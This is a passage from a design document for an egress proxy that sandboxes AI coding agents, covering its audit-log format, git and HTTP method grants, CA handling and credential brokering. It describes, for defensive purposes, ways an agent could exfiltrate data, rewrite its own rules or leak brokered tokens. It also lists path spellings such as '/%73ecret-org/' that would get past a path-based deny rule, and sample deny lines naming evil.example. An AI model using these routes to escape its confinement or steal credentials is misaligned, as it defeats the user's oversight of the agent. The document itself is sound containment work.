- The launcher passes the variable to the proxy container by name, as it passes a forwarded host
  value to the sandbox ("Credential theft", above). So the variable's userinfo is in no argument.
  The proxy container's environment and the proxy's memory hold the credential, and the proxy prints
  only the endpoint.
- The sandbox never sees the variable. The sandbox's own proxy variables name the per-run proxy, as
  `SessionBoundaryTest` asserts.

### The audit line grammar

Connection and inspected-request events use one log line each. A chunked request body and a
WebSocket stream each add a line when they end. Every field is stable for tooling except `<why>`,
the explanation that ends a `deny` or `error` line, which is meant for people and may change:

    <instant> allow         <host> <method> [<target>] [inject=<names>] [<fields>] -> <ip>
    <instant> chunked-end   <host> <method> <target> id=<n> send=<bytes> [incomplete]
    <instant> websocket-end <host> GET <target> id=<n> send=<bytes> recv=<bytes>
    <instant> token-echo    <host> <method> <target> id=<n> replaced=<count>
    <instant> deny          <host> <method> [<target>] [id=<n>] <why>
    <instant> error         <host> <method> [<target>] [id=<n>] <why>

Timestamps use UTC with second precision, for example `2026-08-26T11:59:38Z`. Every line carries a
timestamp, including startup lines; the examples below omit it.

- **`<host>`** is the `CONNECT` target. In a refusal before DNS, the field shows the target as the
  sandbox requested it, which the ruleset need not allow. Once the ruleset allows the host, the
  field shows the normalized name: lowercase, in ASCII, without a trailing dot.
- **`<method>`** is `CONNECT` for tunnel-level events, and the inspected method inside a tunnel.
  - `-`, here and in `<host>`, marks a value that the proxy did not read: the connection ended
    first, or the request was malformed.
  - Outside a tunnel, `-` also stands in the line of every request that the proxy does not accept as
    a `CONNECT` over HTTP/1.1. `<why>` gives the reason, which can include the request's method.
- **`<target>`** appears exactly when a parsed inspected request exists, query string included.
  - The URL is the message that an allowed `GET` can carry ("Exfiltration through allowed network
    traffic", above). So the log records the whole URL, which is also why the log files are
    owner-only.
  - The URL cannot contain every character: the parser refuses a C0 control character or DEL in a
    request target, in a field value (HTAB excepted) or in a `CONNECT` authority.
- **`inject=<names>`** marks an inspected request forwarded with a brokered credential substituted.
  The field names the bindings whose values the request carries ("Who holds a brokered value",
  below).
  - No value is logged. A placeholder spelled as the launch issued it, anywhere in the target,
    prints as the binding's name. So does a bound parameter's value: `?sig=AZURE_SAS_SIG`. A
    percent-escaped spelling of a placeholder prints as sent anywhere else than as a parameter's
    whole value. One case is not covered: the name of a parameter whose value is a placeholder
    prints as sent, a placeholder in that name included (`doc/TODO.md`, "Smaller faults that a
    check of the documents found").
  - A `deny` or `error` line never has an `inject`. An inspected request whose `deny` or `error`
    line has no `id=` sent the origin no credential. For an opaque tunnel, no line says what the
    client sent. A `deny` or `error` line with an `id=` follows the request's `allow` line, and the
    credentials that the `allow` line names may have reached the origin.
  - `login:<name>` names a brokered login whose placeholder the proxy resolved: the access token's,
    or that of a token issued later (`doc/login-brokering-internals.md`, "Brokered agent logins"). A
    binding's name holds no `:`.
- **`<fields>`** follow on an inspected `allow` line, in this order, each except `id=` only when
  the request supplies it (`RequestAudit` in the proxy):
  - `content-length=<bytes>` from a declared `Content-Length`, or `chunked`. The relay forwards
    no more body than the declared length, so `<bytes>` bounds what the origin received.
    - The exception is a refresh or a revoke of a brokered login: the forwarded body holds the
      real token in its placeholder's place, and `<bytes>` stays the client's.
  - `upgrade=websocket` on a WebSocket handshake that a line granted.
  - `id=<n>`, which the request's later lines repeat: its `chunked-end` or `websocket-end` line,
    and a `deny` or `error` line after the `allow` line. `<n>` counts inspected requests from 1 in
    one proxy's log, so a failure names its request among concurrent ones to the same target.
  - `client=<token>`: the start of the `User-Agent`, as far as its characters are in
    `[A-Za-z0-9._:/-]`, and at most 128 of them. The line logs nothing after the token.
  - `cred=<n>`: the index of the request's credential among the distinct credentials the
    proxy has seen on any host, in order of first sight. A new index on a host that already had
    one is a refreshed token, another credential the user configured, or a foreign key.
    - The index counts the values of `x-api-key` and `x-goog-api-key`, and the token of an
      `Authorization` under `Bearer`, `token` or `Basic`, as the client sent them. So a brokered
      placeholder counts as one credential.
    - A signing scheme such as SigV4 sends a new value every request, and prints no field.
    - The proxy keeps a digest of each credential, never the value, in memory for its lifetime.
      Past 1024 credentials, a new one prints `cred=?`.
  - `login=<name>:<decision>`, on a write to a token or revoke endpoint of a brokered login: what
    the proxy decided on the request's body (`doc/login-brokering-internals.md`, "The checks of a
    brokered login's traffic").
    - `login`, `refresh` and `revoke` mark a request that the proxy brokers. `other-client`
      marks a token request that it forwards as another client's, whose answer may bring real
      tokens into the sandbox, and `other-token` a revoke of a token that is not the volume's
      placeholder.
    - The field holds the catalog's name for the login and one of those words, never text from
      the body.
  - `client=` and `cred=` are client-supplied. An attacker's own client omits or copies
    them, so they identify only a foreign client that did neither, and prove nothing.
- **`chunked-end`** ends a chunked request after its `allow` line. `send=<bytes>` counts the payload
  bytes that the relay wrote to the origin, without the chunk framing.
  - `incomplete` marks a body that did not reach the origin in full: the client closed, the chunking
    was malformed, or the origin answered or closed first. The origin may keep what it received.
  - Before the origin answers, a client's close also prints an `error` line, and malformed chunking
    a `deny` line. Either comes after the `chunked-end` line, with the same `id=`.
  - The log records no response status, so `incomplete` is the one sign of an origin that refused
    mid-upload.
- **`websocket-end`** ends a granted WebSocket's stream after its handshake's `allow` line.
  `send=<bytes>` and `recv=<bytes>` count what the relay wrote to the origin and to the client
  after the `101`. The stream's content is unlogged, as a body is.
- **`token-echo`** follows a response that the proxy checks for a brokered login's tokens, in which
  the proxy replaced real tokens of the volume's login outside their declared fields.
  `replaced=<count>` counts them. When a measurement shows the line, declare the field in the login
  catalog.
- Every field, `<why>` included, escapes these characters as a Java or Scala string literal would
  (`\t`, `\u001b`, `\u202e`, `\"`, `\\`): a C0 or C1 control character, DEL, U+2028, U+2029, a
  format character (the bidi controls, zero-width characters, U+00AD), an unpaired surrogate, `"`
  and `\`.
  - Nothing that a request or an origin sends can split a line's fields with a tab, break the line,
    or rewrite, reorder or hide part of the line on the terminal or in the editor reading it.
  - Undoing the escapes gives the field's exact text.
- **`deny`** records a protocol or policy refusal. **`error`** records a connection, origin or relay
  failure without such a refusal. So a count of `deny` lines includes malformed requests, and
  requests whose head the proxy could not read because the client reset or stalled. The count
  excludes the network failures on the origin's side.

The stages emit events such as these:

    # the CONNECT checks — lifecycle steps 1 to 6
    deny - - GET non-CONNECT request
    deny example.com CONNECT port 8080
    deny 169.254.169.254 CONNECT IP-literal target
    deny tracker.example CONNECT host not allowed
    deny telemetry.example CONNECT host denied (rule: deny https://**.example/)
    deny internal.corp CONNECT resolved to non-public address 10.0.0.5
    deny github.com CONNECT audit log cannot be written: No space left on device

    # the TLS checks — steps 8 to 10, after the 200, before any tunnel
    deny github.com CONNECT SNI evil.example differs from target
    deny aicode.googleapis.com CONNECT encrypted ClientHello
    error github.com CONNECT tunnel: Received fatal alert: unknown_ca

    # inspected requests — step 11 onward
    allow github.com GET /owner/repo?tab=readme id=1 -> 140.82.112.3
    allow api.github.com GET /user inject=GH_TOKEN id=2 client=curl/8.5.0 cred=1 -> 140.82.112.5
    allow api.github.com POST /gists content-length=95 id=3 client=curl/8.5.0 cred=1 -> 140.82.112.5
    allow api.github.com POST /gists chunked id=4 client=curl/8.5.0 -> 140.82.112.5
    chunked-end api.github.com POST /gists id=4 send=52428800
    chunked-end api.github.com POST /gists id=5 send=65536 incomplete
    deny api.github.com POST /gists id=5 invalid chunk size
    allow ws.example GET /stream upgrade=websocket id=6 client=claude-cli/2.1.319 -> 203.0.113.9
    websocket-end ws.example GET /stream id=6 send=48213 recv=1032
    deny github.com POST /owner/repo.git/git-receive-pack POST not granted
    deny github.com GET /r.git/info/refs?service=git-receive-pack git push ref discovery
    deny github.com GET /r.git/info/refs?service=git-upload-pack git fetch ref discovery
    deny github.com GET /owner/repo read not granted
    deny github.com GET /owner/repo request body framing header
    deny registry.npmjs.org PUT /lodash PUT not granted
    deny github.com GET /owner/repo Host header evil.example
    deny storage.googleapis.com GET /other-bucket/key path under no line
    deny storage.googleapis.com GET /my-bucket/../other-bucket/key a dot segment in the path

    # opaque tunnels, only through a workspace's `tunnel` line — step 11 onward
    allow aicode.googleapis.com CONNECT -> 203.0.113.12

    # infrastructure — error, never deny
    error internal.example CONNECT resolution: unknown host
    error api.anthropic.com CONNECT tried 160.79.104.10 203.0.113.7: connection timed out
    error github.com CONNECT tried 140.82.112.3: upstream proxy returned 403
    error github.com CONNECT tried 140.82.112.3: upstream proxy http://proxy.example:3128: refused
    error github.com GET /owner/repo origin: certificate expired
    error github.com GET /owner/repo id=7 relay: connection reset
    error api.anthropic.com POST /v1/messages id=10 relay: client: Broken pipe
    error api.anthropic.com POST /v1/messages id=8 client: Connection reset by peer
    error github.com GET /a.tar id=9 relay: 8192-byte response truncated: body ended 100 bytes early
    error github.com - client closed before sending a request

- The `relay:` error records response-body framing and I/O failures after the proxy forwarded the
  response head, including timeouts and resets in close-delimited bodies. The proxy aborts the
  client connection without a clean TLS shutdown, so the client can detect the incomplete download.
  - `relay: client:` is a failed write to the client, such as a client that exits mid-stream. Any
    other `relay:` error is the origin's.
- The `client:` error records the client's failure before the response body: its request body
  ended early, broke or stalled, or the client reset before a response head reached it. `origin:`
  records only the origin leg's failures.
- A client closing without sending a request is not a refusal, since pooled clients routinely
  discard unused connections. The proxy logs such a close as `error`. A partial request header
  instead counts as malformed input, and the proxy logs it as `deny`. The proxy also logs `deny` for
  a client that resets the connection, or sends nothing for ten seconds, before its request header
  is complete.
- A refused request's `403` body is the agent's copy of `<why>`, with the next step under it
  (`RefusalAdvice` in the proxy). The advice is for the agent and never enters the log. The log is
  for the person who has this document.

Startup lines precede these events and use a separate format. They record, in order:

1. the transport: direct, or the upstream proxy and its addresses resolved at startup;
1. the ruleset in `--print-ruleset` format, its digest, and summary counts. The digest excludes
   metadata about the workspace's rule file, so different files that resolve to the same ruleset
   have the same digest;
1. grants exceeding a host's defaults;
1. the credential catalog's and the login catalog's digests;
1. warnings;
1. the inspection summary;
1. the brokered credentials' bindings, when a launch has any, the credential-locked hosts, and each
   preset credential's placeholder;
1. the volume's logins, as a `logins reported:` line, when the proxy brokers a login;
1. the ready line, with the listening port.

The `logins reported:` line contains text from a body: each login's email address, the user's ID at
the provider, and the names of its org and its project, from the token response of its login. Under
`--accept-any-login`, a `login held:` line contains the same fields for the unconfirmed login, or
`{}` after its client revoked it. No other line contains text from a body. After the user's answer,
the proxy logs `held login stored` or `held login not confirmed as stored:` with the reason. JSON's
escapes keep a name from adding a line or a control character. An address or a name that holds a
token of the login, or of the login that it replaces, is left out of the store and so of the line; a
login whose ID holds one is refused.

- A proxy also logs the line after a login or a revoke changes it. The container that
  `--reset-login` runs prints it to the launcher, which saves it and shows the user the other lines.
- The launcher saves the latest line per volume under its state root, for the banner. A reset that
  removes the volume removes the saved line; the run's log keeps its copies until the run's logs are
  deleted.
- A volume that you remove with podman leaves its saved line behind. `--reset` then removes the
  line of the workspace's own volume, and `--reset-all` every saved line.

The lines have no peer-address field, because the per-run internal network has one client
container.

### Reading without being able to write

The catalog grants `read git-fetch` to three Git hosting services:

1. `github.com`
1. `codeberg.org`
1. `gitlab.com`

These grants allow `git clone` and `git fetch`. An opaque tunnel would also carry `git push`, and so
would let the agent upload workspace contents wherever the agent has access.

The rest of the catalog has only `read`, which allows `GET` and `HEAD` with no body and no `POST` at
all:

- the GitHub content hosts;
- the documentation and reference sites;
- the package registries and toolchain downloads;
- the content CDNs;
- the container-image pull hosts.

The `POST` that a grant allows must not reach a host without that grant. On a content host whose
paths anyone can choose, a path that mimics `git-upload-pack` would pass under the git rule.

The proxy image's `defaults/host` file is the authoritative list of the catalog's hosts and their
grants, with comments on what many of them serve. "What is inside TLS", above, says what stays
opaque and why.

For each inspected request, the proxy terminates TLS and checks the grants in the resolved scope
with the longest literal path match (`doc/egress-proxy.md`, "The rule file"):

- `read`: bodyless `GET` and `HEAD`, except the two Git discovery requests below and a WebSocket
  handshake, which falls under `upgrade=websocket`. The Git exception covers any spelling that
  percent-decodes once to one of those requests, as a forge's router decodes before routing.
- `git-fetch`: the ref discovery and the transfer step of `clone` and `fetch`.
  - The ref discovery is `GET .../info/refs?service=git-upload-pack`.
  - The transfer step is a `POST` to a path of at least two nonempty segments followed by
    `/git-upload-pack`, with no `#` in the path. An origin that ends the path at `#` would route
    the request by what precedes the `#`.
  - Git sends fetch-negotiation data as a `POST` and receives a packfile in the response, so
    granting only `read` would prevent cloning.
  - The discovery request also requires `git-fetch`, so a clone without the transfer grant fails at
    its first request rather than its second.
- `method=POST` on GitHub's two default login rules, `/login/device/code` and
  `/login/oauth/access_token`. These rules serve GitHub's OAuth device flow, which is how Copilot
  CLI logs in.
  - The second path is GitHub's general token endpoint, shared with the web flow's code exchange.
    The web flow's redirect cannot reach the sandbox.
  - These grants are method-and-path grants. The payload limitations under "Exfiltration through
    allowed network traffic" apply here too.
  - A session can initiate device authorization for a GitHub OAuth app. Completing that flow
    requires user authorization on GitHub's device page.
- `method=`: the listed HTTP methods at that path, inspected and logged. Beyond the login pair, the
  defaults grant all four write methods, `POST`, `PUT`, `PATCH` and `DELETE`, only in two places: at
  the roots of the inspected model hosts and of agy's and Kiro's login hosts, and under the paths of
  the login requests at `platform.claude.com` and `auth.openai.com`, such as `/v1/oauth/` ("What is
  inside TLS").
  - The `anthropic` preset also grants `POST` at `platform.claude.com/docs/mcp`, Anthropic's
    documentation server. Each of its tools takes search words, a documentation path or an API
    path, and none is described as taking another server's address. A query there can still carry
    workspace data to Anthropic, as a request to its model host can.
  - `doc/egress-rule-example/npm-audit/rule` is the measured case: a `POST` to the audit endpoint
    that the image's npm uses at install time. Older npm endpoints are refused and logged without
    failing the installation.
  - Audit is off by default because the request sends a package and version inventory. The
    inventory includes names that the `GET`s to the registry never contain, such as private-registry
    and Git dependencies in a lockfile. The request does not send dependency edges. Enabling
    install-time vulnerability warnings allows that disclosure.
- `upgrade=websocket`: a WebSocket handshake at that path, and the stream after a checked `101`,
  relayed unparsed. The defaults' one such line is Claude Code's `/voice` path
  (`defaults/preset/anthropic`).
  - The handshake is a `GET` with one `Upgrade: websocket` and one `Sec-WebSocket-Key`, and the
    word grants no other request there.
  - The stream can send any number of bytes each way. The log records the totals (`websocket-end`),
    as it records a body's size.
- Nothing else.
  - `POST .../git-receive-pack` is the push, and is refused. The push's ref discovery,
    `GET .../info/refs?service=git-receive-pack`, is refused too, although it is a `GET`, so that
    `git push` fails at its first request rather than its second.
  - The exception is a line that grants `POST` at the repository: the workspace's own visible
    grant.
  - `PUT`, `PATCH` and `DELETE` are refused where no line grants the method, and so is every other
    `POST`.

A policy refusal returns `403` inside the tunnel, with the reason and suggested next step, and
produces a `deny` audit line ("The audit line grammar", above). Malformed HTTP receives `400` and is
also logged as `deny`. Inspection records requested methods and targets, rather than only
connections to the host.

Consequences under the default grants follow. A workspace can explicitly grant the relevant methods.

- GraphQL requests using `POST` are refused, including read-only queries. Distinguishing a query
  from a mutation would require interpreting the payload, which the proxy does not do. If an
  endpoint supports GraphQL over bodyless `GET`, `read` governs those requests, just like REST
  reads. Each host's documentation describes its authentication requirements:
  - [GitHub's GraphQL API](https://docs.github.com/en/graphql/guides/forming-calls-with-graphql)
    requires authentication.
  - [GitLab](https://docs.gitlab.com/api/graphql/) supports anonymous queries, so refusing `POST`
    queries can cost GitLab reads even without a stored token.
  - Codeberg uses the [Forgejo API](https://forgejo.org/docs/latest/user/api/usage/). The Forgejo
    API's bodyless REST `GET` reads remain allowed under the defaults.
- The LFS batch endpoint is not opened. The endpoint takes a `POST` whose body chooses between
  download and upload: another request whose meaning is in the body. Public-repository LFS batch
  downloads can be anonymous.
  - The image ships git-lfs. The proxy enforces this restriction: it refuses the batch requests.
  - The refusal makes `git lfs pull` fail, but leaves some LFS content reachable:
    - GitHub serves individual LFS files at media.githubusercontent.com, which is in the defaults.
    - GitLab documents GET downloads through its
      [raw-file API](https://docs.gitlab.com/api/repository_files/#get-raw-file-from-repository),
      with `lfs=true`, and its
      [archive API](https://docs.gitlab.com/api/repositories/#get-file-archive),
      with `include_lfs_blobs=true`.
  - These downloads remain subject to the destination rules, including any redirected destination.
  - `doc/TODO.md` records the download-only inspection that would allow LFS batch downloads.

Each inspected connection carries one request and its response, then closes, unless the request is
a granted WebSocket handshake (below). The proxy forwards the request with validated body framing:

- The proxy adds `Connection: close` to a request that has a `Content-Length`, 0 included, or a
  `Transfer-Encoding`, and closes the connection to the origin after every response. This removes
  connection reuse as a request-smuggling path, without assuming that the origin parses every byte
  identically.
  - A request with neither goes without `Connection: close`. The proxy sends nothing after the
    request's head, so the origin has no bytes to take for a second request.
- The proxy validates the response's framing to detect truncation.
- Ambiguous framings are refused rather than resolved: a `Content-Length` beside a
  `Transfer-Encoding`, conflicting `Content-Length` values, or a `Content-Length` that is neither
  one decimal count nor a list of them. A count repeated with one value is accepted, and the origin
  receives it once.
- ALPN is restricted to `http/1.1` so the proxy can parse the request.
- `Upgrade` is refused, so no cleartext HTTP/2 can turn the one inspected request into a stream the
  proxy no longer reads. The exception is a WebSocket at a path that an `upgrade=websocket` line
  names:
  - The stream begins only after the origin's `101` carries `Upgrade: websocket` and the
    `Sec-WebSocket-Accept` derived from the request's key. An origin that switches without
    computing the value would let the client send requests that the proxy neither authorizes nor
    logs, so that answer ends the connection.
  - The check does not prove that the origin speaks WebSocket afterwards: an endpoint that reflects
    a client's headers can return the value, which the client can compute.
  - After the `101`, the proxy parses nothing. The stream is a third treatment, opaque after an
    inspected handshake (`doc/design.md`, "WebSocket only at a path that a line names").

### Who holds the CA key

- Each launch creates a CA for its run, and never writes the CA's private key: the key stays in the
  launcher's memory, signs the run's leaf there, and is gone when the launcher exits.
  - So no file holds a key that the agent could read or replace for a later session.
  - A run's CA cannot be used to read another run's traffic.
- A host command's proxy has a CA of its own, whose key is never written either ("Run on host",
  below).
- Each launch whose ruleset inspects a host issues the leaf with the CA, naming the inspected set
  that the launch resolved.

The proxy container gets only one leaf certificate and that leaf's own key, bind-mounted read-only.

- The leaf names exactly this workspace's resolved inspected set: the inspected hosts after the
  workspace's profile and `egress/rule` apply.
- The launcher has no list of its own of that set. At launch the launcher reads the hosts from the
  `allow` lines of the proxy image's own `--print-ruleset`, under the same rules. So a custom proxy
  image, or a workspace that adds an inspected host, gets a matching leaf, and no second list can
  drift.
  - The launcher reuses an earlier launch's output only for the same image, options and rule file
    (`AgentSandboxLauncher.launchRules`).
- The launcher gives the proxy the leaf whenever that set has a host. A proxy that is given no
  certificate and starts has inspection off, and every allowed host is then an opaque tunnel. With
  a credential or login configuration that needs inspection, it refuses to start instead: a brokered
  credential, or, where the ruleset inspects a host of the login, an allowed account or
  `--accept-any-login`.
- A proxy that is given a certificate refuses to start unless the certificate names exactly the
  inspected set of the ruleset it resolved:
  - a missing name would cause a TLS error for an allowed inspected host;
  - an extra name would let the proxy authenticate as a host outside its inspection set,
    potentially including a host that a workspace's `tunnel` line keeps opaque.

The sandbox trusts that CA through:

- a bundle assembled on the host from the image's own CA bundle plus the run's CA, mounted
  over `/etc/ssl/certs/ca-certificates.crt`;
- for the programs with a trust store of their own rather than the system's, variables that point
  at the same file: `SSL_CERT_FILE`, `CURL_CA_BUNDLE`, `REQUESTS_CA_BUNDLE`, `NODE_EXTRA_CA_CERTS`
  and `GIT_SSL_CAINFO`.
  - The Codex CLI, a statically linked binary, reads `SSL_CERT_FILE` (or its own
    `CODEX_CA_CERTIFICATE`).
  - Measured with codex-cli 0.155.1 logged in with an API key, against a local server whose CA is
    only in that file (2026-09-22): Codex's HTTPS requests and its websocket connection both
    complete the TLS handshake. Without the variable, both fail with `UnknownIssuer`.
  - Under the default rules the proxy presents this CA's leaf to Codex at `chatgpt.com` and
    `api.openai.com`, and its turns complete (`ko-agent-egress-proxy/doc/preset/openai-evidence.md`
    records the measurement).

The image's JDK reads none of the above: a JVM consults a `cacerts` keystore and a
`net.properties` file. So the launcher mounts prepared copies of those two files as well:

- The image ships `ko-sandbox-jdk-use-proxy`. The script imports the CA into one JDK's store with
  that JDK's own `keytool`, and appends the proxy to that JDK's `net.properties`.
- The launcher runs the script on the image's own JDK in a throwaway container with no network and
  no CA, once per image, and copies the files out. Each launch adds its run's CA to a copy of the
  store under the script's alias, and mounts both files read-only over the originals.
  - `JAVA_HOME` is read from the image's own environment. So the launcher never hardcodes the
    arch-dependent Temurin directory, and an image without a JDK skips the mounts.
  - The mounted store keeps every root that the image ships. Dropping a root would stay invisible
    until a TLS client reaches an origin signed by that public CA. So `JdkTrustTest` checks that
    adding the CA keeps the store's entries, and `SessionBoundaryTest` checks the mounted store for
    one public root and for more than 100 entries. No test compares the complete root set.
  - The CA goes into the store at launch rather than into the image, since each run's CA
    postdates the image.

Programs not covered by the launcher's prepared trust stores need separate handling:

- A JVM that the agent installs itself (`cs java --jvm ...`) brings its own untouched store.
  - `ko-sandbox-jdk-use-proxy` gives that JVM both the CA and the proxy from inside, in one command.
  - The certificate that the script reads is mounted beside the agent instructions. That
    certificate is the same public one already inside the bundle.
- Maven, which a workspace's `./mvnw` brings, trusts what its JDK trusts. But by default Maven takes
  the proxy from its settings, not from `HTTPS_PROXY` or the JDK's `net.properties`.
  - The image ships a `~/.m2/settings.xml` that names the proxy
    (`container/ko-agent-sandbox/m2/settings.xml`).
  - On the host the supervisor passes the resolver's `aether.connector.http.useSystemProperties`
    and `aether.transport.apache.useSystemProperties` instead (`doc/run-on-host-internals.md`,
    "Maven").
- A GraalVM native image, such as the `cs` and `scala` launchers, has no `conf/` and reads no
  variable. So the proxy and CA settings are `-D` options in `KO_AGENT_SANDBOX_JAVA_OPTS`, which the
  agent passes by hand.

### Who holds a brokered value

A value bound with `--egress-cred` or selected with `--egress-preset-cred` is held in memory by the
launcher, the runner, a supervisor starting a proxy, and each proxy given the value:

- No file holds the value, and neither does the environment or an argument of any process that the
  launcher starts. The launcher removes the bound variable from the environment that its processes
  inherit, and passes the value through a pipe (`doc/design.md`, "Credential brokering at the egress
  proxy").
- The environment that the launcher was started with keeps the value as the user gave it, for as
  long as a resident launcher runs. Withholding changes only what the launcher's children inherit.
- Each proxy is given the bindings whose host it inspects, and the preset credentials with a host
  that it inspects, and no other.
- A proxy is the ruleset's single point of trust, and also holds the credentials sent through it.
  Compromising the proxy compromises both.

Brokering protects the value only while the rewrite is the one route by which a host credential
enters a request. No other host channel that authenticates, such as an SSH agent's socket or a key,
is mounted ("Credential theft"; `SessionBoundaryTest`'s check of every mount).

What brokering leaves open:

- The agent uses the credential at the bound host, within the methods granted there, on every
  repository or resource its issuer's scope reaches.
- The placeholder tells the session that the bound variable exists and where the proxy substitutes
  it.
- The placeholder of a value with a recognized token prefix is in the value's format, unless that
  format leaves too few random characters. Such a placeholder shows the value's prefix and length,
  where its `-`, `.`, `_` and `~` are, and whether each letter or digit is a digit, an upper-case
  letter or a lower-case letter. Any other placeholder shows nothing of its value
  (`doc/egress-proxy.md`, "Where the value goes").
- A response that echoes the credential reaches the sandbox, because responses are not rewritten. A
  bound header that the service stores or sends back is such a route (`doc/egress-proxy.md`, "Where
  the value goes"). So is a write that answers with a new credential.
  - A brokered login's checked responses are rewritten, and the login catalog refuses the known
    writes that answer with a new credential. A credential-creating route that the catalog does not
    list returns its credential unrewritten, as an echo does; each release's measurement checks the
    response of every new write at an API host for one (`doc/agent-measurement.md`, "The measurement
    suite").
- A preset credential's placeholder lasts as long as the persistent volume, whose `store` holds it
  out of the sandbox's view ("What the persistent volume holds", above). A placeholder that a
  session wrote into the workspace is still substituted in later sessions on that volume. The store
  does not hold the credential's value.

What a brokered login leaves open (`doc/login-brokering.md`):

- A proxy can read every login in its volume's store, including those of agents that its session
  never runs. Without brokered logins, it holds only the credentials sent through it.
- Any process in the session uses the login through the proxy while the session runs: the proxy
  cannot tell the agent's request from another process's ("What the persistent volume holds").
- A placeholder permits what its latest login's scopes permit at the provider. A login with
  other scopes replaces the login, and the user grants those scopes in the host's browser, where
  the proxy sees nothing.
- While a login runs, the session holds what completes it, such as an authorization code and its
  verifier. A process that sends both out before the client exchanges them lets their receiver
  obtain the tokens elsewhere.
- OpenCode's "Sign in with ChatGPT" receives its login's real ID token, whose signature OpenCode
  checks. A process that reads it there can send it out: it names the account, with its email
  address. It authorizes no inference by itself: "A valid ID token alone does not authorize
  ChatGPT plan usage" (`ko-agent-egress-proxy/doc/preset/openai-evidence.md`, "Sign in with
  ChatGPT for open-source clients"). Open: whether `auth.openai.com` exchanges it for another
  credential (`doc/plan-login-brokering.md`, "Open questions"). A refresh's ID token is a
  placeholder.
- Claude Code's Remote Control lets whoever holds the account's claude.ai login send prompts to
  the session, and the service that dispatches a session sets its model, its effort and text of its
  system prompt. Brokering changes neither.
- The sandbox reads `x-ccr-ticket-session`, a value that the server issues to a Remote Control
  worker beside its session token. Open: whether it authorizes anything without that token.
- The proxy checks the answers to a Remote Control worker for a new token only at the worker's
  registration and its heartbeat. The other answers can contain the conversation, and the proxy
  forwards them unchecked: a token that a later release puts there would reach the sandbox.
- A login in a launch without brokering writes real tokens into the client's credential record,
  where they stay until the client replaces that record.

### Why the rules are per workspace, in the workspace, and read-only

A single shared rule file would combine the access requirements of otherwise unrelated workspaces.
Per-workspace rules let a repository that only reads public documentation use different grants from
a repository that holds credentials. The rules can be reviewed in a pull request alongside the code
they serve.

Without separate protection, an agent with a writable workspace could rewrite the rules for the next
session. The workspace-mode protections prevent this ("A workspace loosening its own confinement",
above). The launcher also rejects:

- a symlink or any other non-directory object at the boundary-directory path;
- an unrecognized entry, such as a misspelled `egres/`, notes or a backup. Such an entry fails the
  launch instead of being silently ignored.
  - The same rule applies within `egress/` (`doc/egress-proxy.md` lists the refusals).
  - Dot-named editor and OS metadata are excepted, since no configuration will ever be named that
    way.

What remains is "A repository that ships wide egress rules", above.

### Adding hosts, not patterns

The rule file's lines name exact hostnames, as URLs. The one wildcard is `**.domain`, on the denial
side: `deny https://**.domain/`. This asymmetry is deliberate.

Exact-host grants make the allowed destinations explicit and enumerable for review. Wildcard
grants would also allow matching hosts added later:

- For a shared apex like a cloud provider's, `allow https://*.example.com/` could allow names that
  an attacker can register or take over. The breadth is in the grant, not the matcher, so no careful
  pattern syntax removes it.
- For an inspected host, an open-ended subtree also cannot satisfy the design's certificate
  check: the leaf issued at launch must enumerate the inspected host set.

Grants therefore name exact hosts, and no profile allows a host that no rule names (`doc/design.md`,
"No profile that allows hosts no rule names").

A line grants exactly its words, under the path it names, and nothing else on the host. Nothing is
implied, so a line with no grant word is refused rather than read as `read`. `doc/egress-proxy.md`,
"The rule file", has the grammar, the order in which the lines apply, and how a request finds its
line. What follows is why.

A `deny` names a host or a subtree, never a path. A grant by path needs one spelling that works,
while a denial by path needs every spelling that reaches the tenant. The proxy compares literally,
and cannot know those spellings. With the defaults granting `git-fetch` on `github.com`, these
spellings would bypass a hypothetical `deny https://github.com/secret-org/`:

- `/%73ecret-org/…`, which misses the deny, matches the root line and is allowed, because GitHub
  decodes `%73` to `s`;
- `/Secret-Org/…`, because GitHub folds case;
- `/secret-org./` and `/secret-org;v=1/`, on an origin that strips a segment's trailing dot or a
  `;parameter`;
- `/orgs/secret-org` or a search page, which reach the organisation under paths the deny never
  named.

Each such spelling gains access: a denial by path fails open. The ordering that the grammar gives
instead, a host-wide `deny` with the narrower `allow` beneath it, fails closed. Every spelling that
misses the narrower allow stays governed by the host-wide deny and is refused. A case-folding
keyword would close one of these spellings on one origin, and none of the others.

The login catalog selects by path what it refuses and what it checks, outside the rule file: the
writes that answer with a new credential, and the token responses that the proxy rewrites. At a host
that a brokered login names, the proxy therefore refuses a write whose path is not in a rule path's
canonical form, so each such path has one spelling there. Where the catalog checks reads too, at
`api.anthropic.com`, the proxy also refuses such a read when it carries the login's placeholder. A
spelling that the origin routes within that form, such as another letter case at an origin that
folds it, still passes, and each login's measurement probes for one (`doc/plan-login-brokering.md`,
"Measuring a login").

A path on an `allow` line, written after a host-wide `deny`, restricts access relative to a
whole-host grant. The path does not prove tenant isolation for every possible origin. The proxy
checks a request path's syntax and matches the path literally, without reproducing the origin's
handling of percent-escapes, `..`, backslashes, empty segments or letter case:

- A rule's path must be in canonical form, one spelling per path, or the launch fails
  (`doc/egress-proxy.md`, "The rule file").
- Checks on request spellings depend on the matched scope (`doc/egress-proxy.md`, "The rule file").
  A read under the root is exempt: there the read has the host's least grants, and gains nothing by
  decoding.
- The rule excludes two kinds of path:
  - a path that the origin would have accepted and this rule refuses;
  - a path whose only spelling escapes an ASCII character other than a space, such as `%2F` inside
    a Cloud Storage object name. Such a path cannot be narrowed at all.
- A path in the wrong case fails closed alike on GitHub, where `/MyOrg/` and `/myorg/` are one
  owner, and on Cloud Storage, where they are two buckets.
- The proxy does not follow redirects. A client that follows a redirect sends a new request, which
  must independently satisfy the rules for its destination and path. An earlier grant does not
  authorize the redirected request.
- A path grant does not bound the message ("Exfiltration through allowed network traffic", above).

The catalog grants whole-host access to public Git hosting services by default. A workspace that
needs access to one owner can deny the host and then allow that owner's path.

Three forms of widening are allowed but made explicit:

- A `method=POST` grant that covers a repository's discovery and `git-receive-pack` paths allows
  push. The launch's widening report and `--egress-effective` show that grant.
- An `upgrade=websocket` grant opens a stream that the proxy does not parse. The launch's widening
  report and `--egress-effective` show it as they show a `POST` grant.
- A `tunnel` grant for a host that the defaults inspect requires `deny defaults` followed by the
  workspace's complete ruleset. This makes the loss of inspection and request-level auditing an
  explicit decision about the whole ruleset. Restricting an existing tunnel to inspected reads
  requires only a deny and an allow for that host.

A wildcard *removal* is the mirror image. A removal only ever shrinks what is allowed, so its worst
case is denying a wanted host, which fails closed, never reaching a new host.

- `**.foo.com` is the concise way to drop a provider that ships several subdomains, without
  re-listing the provider's current ones.
- `deny preset <name>` covers every host that the image's preset lists, so the line needs no edit
  when the provider's endpoints change (`doc/egress-proxy.md`, "The rule file").

